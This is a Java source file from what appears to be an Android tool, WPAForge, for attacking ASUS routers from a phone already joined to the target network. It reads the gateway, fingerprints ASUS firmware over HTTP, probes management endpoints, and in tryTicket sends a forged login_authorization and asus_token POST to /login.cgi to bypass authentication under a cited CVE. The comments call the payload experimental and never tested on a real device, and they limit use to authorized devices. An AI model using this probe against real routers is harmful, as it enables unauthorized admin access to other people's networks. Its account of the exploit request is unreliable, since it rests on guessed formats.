package io.github.wlmosv_png.wpaforge.audit;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;

/**
 * 路由器「管理面」探测逻辑（ASUS CVE-2026-93489 / CVE-2026-75753 相关）。
 *
 * <h3>定位<\/h3>
 * 这是 WPAForge「在网之后」的一环：手机先连上目标网络，再对**网关**发 HTTP 探测，
 * 判断它是不是一台**华硕**路由器、管理端点是否存在「未认证即可访问」的暴露，
 * 并按 CVE 描述做一次**实验性**的访问票伪造尝试。
 *
 * <h3>为什么不碰射频<\/h3>
 * 这些漏洞都是**管理面（HTTP\/管理接口）**，不是 802.11 帧攻击。手机用普通
 * WiFi 连上后走 HTTP 就能探测，不需要 monitor\/注入 —— 这也是本机（无 monitor
 * 能力）唯一能真实落地、可复现的利用面。
 *
 * <h3>诚实边界（务必写进界面）<\/h3>
 * <ul>
 *   <li>仅在**已连上目标网络**（与路由器同网段）时有效。</li>
 *   <li>只对**存在对应漏洞的华硕型号**（如 3.0.0.6_102 系列）有意义；
 *       其它厂商\/新固件不会命中。</li>
 *   <li>**票伪造是实验性载荷**：公开披露只给出漏洞现象，未给出可复现的请求格式，
 *       本实现按已知华硕登录接口形态做一次尝试，**未在真机验证**，命中率不保证。
 *       未检测到华硕设备时，票伪造会直接跳过。</li>
 *   <li>仅用于**自有或已授权**设备。</li>
 * </ul>
 *
 * <p>纯逻辑，不依赖 Android UI；HTTP 用 {@link HttpURLConnection}，短超时、非破坏性。
 */
public final class RouterMgmtProbe {

    private RouterMgmtProbe() {}

    /** 探测结果。字段均为「观测到的事实」，不做未验证的成功推断。 */
    public static final class Result {
        public String gateway = "";          // 默认网关（点分）
        public int homePort = 80;             // 首页实际可访问的端口（80/8080/81）
        public boolean gatewayOk = false;     // 是否拿到默认网关
        public boolean reachable = false;     // HTTP 是否能连上网关
        public String serverHeader = "";      // HTTP Server 头
        public String title = "";             // 首页 <title>
        public boolean asusLike = false;     // 是否疑似华硕
        public String modelHint = "";         // 从页面里捞到的型号线索（RT-xxx 等）
        public final List<String> endpoints = new ArrayList<>(); // "path -> HTTP 状态"
        public int ticketStatus = -1;        // 票伪造尝试返回的 HTTP 状态，-1 未尝试
        public String ticketNote = "";       // 票伪造的补充说明
        public String error = "";            // 探测过程里的致命错误（超时\/无网关）
    }

    /**
     * 从 {@code /proc/net/route} 读默认网关。
     * 格式：每行 16 列，第 2 列 Destination、第 3 列 Gateway（小端十六进制）。
     * 默认路由 Destination = 00000000，取其 Gateway。
     */
    public static String defaultGateway() {
        try (InputStream in = new java.io.FileInputStream("/proc/net/route")) {
            byte[] buf = new byte[8192];
            int n = in.read(buf);
            if (n <= 0) return "";
            String text = new String(buf, 0, n, StandardCharsets.ISO_8859_1);
            String[] lines = text.split("\n");
            for (String line : lines) {
                String[] cols = line.trim().split("\\s+");
                // 表头行跳过；找 Destination 为 00000000 的行
                if (cols.length < 3) continue;
                if ("Iface".equalsIgnoreCase(cols[0])) continue;
                if (!"00000000".equals(cols[1])) continue;
                return hexToIp(cols[2]);
            }
        } catch (Exception e) {
            return "";
        }
        return "";
    }

    private static String hexToIp(String hex) {
        if (hex == null || hex.length() != 8 || !hex.matches("[0-9a-fA-F]+")) return "";
        try {
            int ip = Integer.parseInt(hex, 16);
            return ((ip >> 24) & 0xFF) + "." + ((ip >> 16) & 0xFF) + "."
                    + ((ip >> 8) & 0xFF) + "." + (ip & 0xFF);
        } catch (Exception e) {
            return "";
        }
    }

    /** 拼探测用的基础 URL：IPv6 网关需加方括号，否则 URL 非法。 */
    private static String base(String gw) {
        return "http://" + (gw.contains(":") ? "[" + gw + "]" : gw);
    }

    private static String base(String gw, int port) {
        return base(gw) + ":" + port;
    }

    /** 一键探测：网关 + 指纹 + 端点状态 +（可选）实验性票伪造。 */
    public static Result probe(String gatewayHint, boolean doTicket) {
        Result r = new Result();
        r.gateway = (gatewayHint == null || gatewayHint.isEmpty()) ? defaultGateway() : gatewayHint;
        r.gatewayOk = !r.gateway.isEmpty();
        if (!r.gatewayOk) {
            r.error = "未取得默认网关（可能未连接 WiFi）";
            return r;
        }

        // ---- 首页 + 指纹（80 → 8080/81 回退）----
        HttpResp home = get(base(r.gateway, 80) + "/");
        if (home.status <= 0) {
            for (int p : new int[]{8080, 81}) {
                HttpResp h2 = get(base(r.gateway, p) + "/");
                if (h2.status > 0) { home = h2; r.homePort = p; break; }
            }
        }
        if (home.status > 0) {
            r.reachable = true;
            r.serverHeader = home.server;
            r.title = extractTitle(home.body);
            r.asusLike = looksAsus(home.server, home.body);
            r.modelHint = extractModel(home.body);
        } else {
            r.error = "网关不可达（HTTP 无响应）";
            return r;
        }

        // ---- 管理端点状态（非破坏性 GET）----
        String[] paths = {"/login.cgi", "/apply.cgi", "/cgi-bin/status.asp", "/about.asp", "/status.asp"};
        for (String p : paths) {
            HttpResp ep = get(base(r.gateway, r.homePort) + p);
            r.endpoints.add(p + " -> " + (ep.status > 0 ? String.valueOf(ep.status) : "无响应"));
        }

        // ---- 实验性票伪造（CVE-2026-93489）----
        if (doTicket) {
            if (!r.asusLike) {
                r.ticketNote = "未检测到华硕设备，票伪造已跳过";
            } else {
                tryTicket(r);
            }
        }
        return r;
    }

    /**
     * 实验性「访问票伪造」尝试。
     *
     * <p>按华硕登录接口的常见形态，POST {@code /login.cgi}，带一个**伪造**的
     * {@code login_authorization} 与 {@code asus_token}，观察返回：若在**没有有效
     * 口令**的情况下返回 200\/会话令牌，即与 CVE 描述的「未认证伪造访问票」一致。
     * 只发一次、不改配置、不持久化。**未在真机验证**，结果如实回报。
     */
    private static void tryTicket(Result r) {
        try {
            HttpURLConnection conn = (HttpURLConnection) new URL(
                    base(r.gateway, r.homePort) + "/login.cgi").openConnection();
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(2500);
            conn.setReadTimeout(2500);
            conn.setInstanceFollowRedirects(false);
            conn.setRequestProperty("User-Agent", "WPAForge-RouterAudit/1.0");
            // 伪造的登录授权：base64("admin:") —— 不含任何真实口令
            String fakeAuth = Base64.getEncoder().encodeToString("admin:".getBytes(StandardCharsets.UTF_8));
            conn.setDoOutput(true);
            String body = "login_authorization=" + fakeAuth + "&asus_token=forged";
            byte[] bb = body.getBytes(StandardCharsets.UTF_8);
            conn.setRequestProperty("Content-Length", String.valueOf(bb.length));
            conn.setFixedLengthStreamingMode(bb.length);
            try (OutputStream os = conn.getOutputStream()) { os.write(bb); }
            r.ticketStatus = conn.getResponseCode();
            r.ticketNote = "实验性载荷，未验证；HTTP " + r.ticketStatus
                    + (r.ticketStatus == 200 ? "（未认证即返回，疑似命中）" : "（未命中，需真机校准）");
        } catch (Exception e) {
            r.ticketNote = "实验性载荷，未验证；请求失败：" + e.getClass().getSimpleName();
        }
    }

    private static boolean looksAsus(String server, String body) {
        String s = (server + " " + body).toLowerCase();
        return s.contains("asus") || s.contains("asusteck") || s.contains("rt-ax")
                || s.contains("rt-ac") || s.contains("rt-rt") || s.contains("asus-router")
                || s.contains("web server") && s.contains("asus");
    }

    private static String extractModel(String body) {
        java.util.regex.Matcher m = java.util.regex.Pattern
                .compile("(RT-[A-Z]{1,3}\\d{2,5}[A-Z]{0,3})").matcher(body);
        return m.find() ? m.group(1) : "";
    }

    private static String extractTitle(String body) {
        java.util.regex.Matcher m = java.util.regex.Pattern
                .compile("<title[^>]*>(.*?)<\\/title>", java.util.regex.Pattern.CASE_INSENSITIVE
                        | java.util.regex.Pattern.DOTALL).matcher(body);
        return m.find() ? m.group(1).trim() : "";
    }

    private static final class HttpResp {
        int status;
        String server;
        String body;
    }

    private static HttpResp get(String url) {
        HttpResp r = new HttpResp();
        try {
            HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(2500);
            conn.setReadTimeout(2500);
            conn.setInstanceFollowRedirects(false);
            conn.setRequestProperty("User-Agent", "WPAForge-RouterAudit/1.0");
            r.status = conn.getResponseCode();
            r.server = conn.getHeaderField("Server");
            if (r.server == null) r.server = "";
            InputStream is = r.status >= 400 ? conn.getErrorStream() : conn.getInputStream();
            r.body = readBody(is, 64 * 1024);
        } catch (Exception e) {
            r.status = -1;
            r.body = "";
        }
        return r;
    }

    private static String readBody(InputStream is, int max) {
        if (is == null) return "";
        try {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] b = new byte[4096];
            int total = 0;
            int n;
            while ((n = is.read(b)) > 0 && total < max) {
                bos.write(b, 0, n);
                total += n;
            }
            return new String(bos.toByteArray(), 0, total, StandardCharsets.ISO_8859_1);
        } catch (Exception e) {
            return "";
        }
    }
}
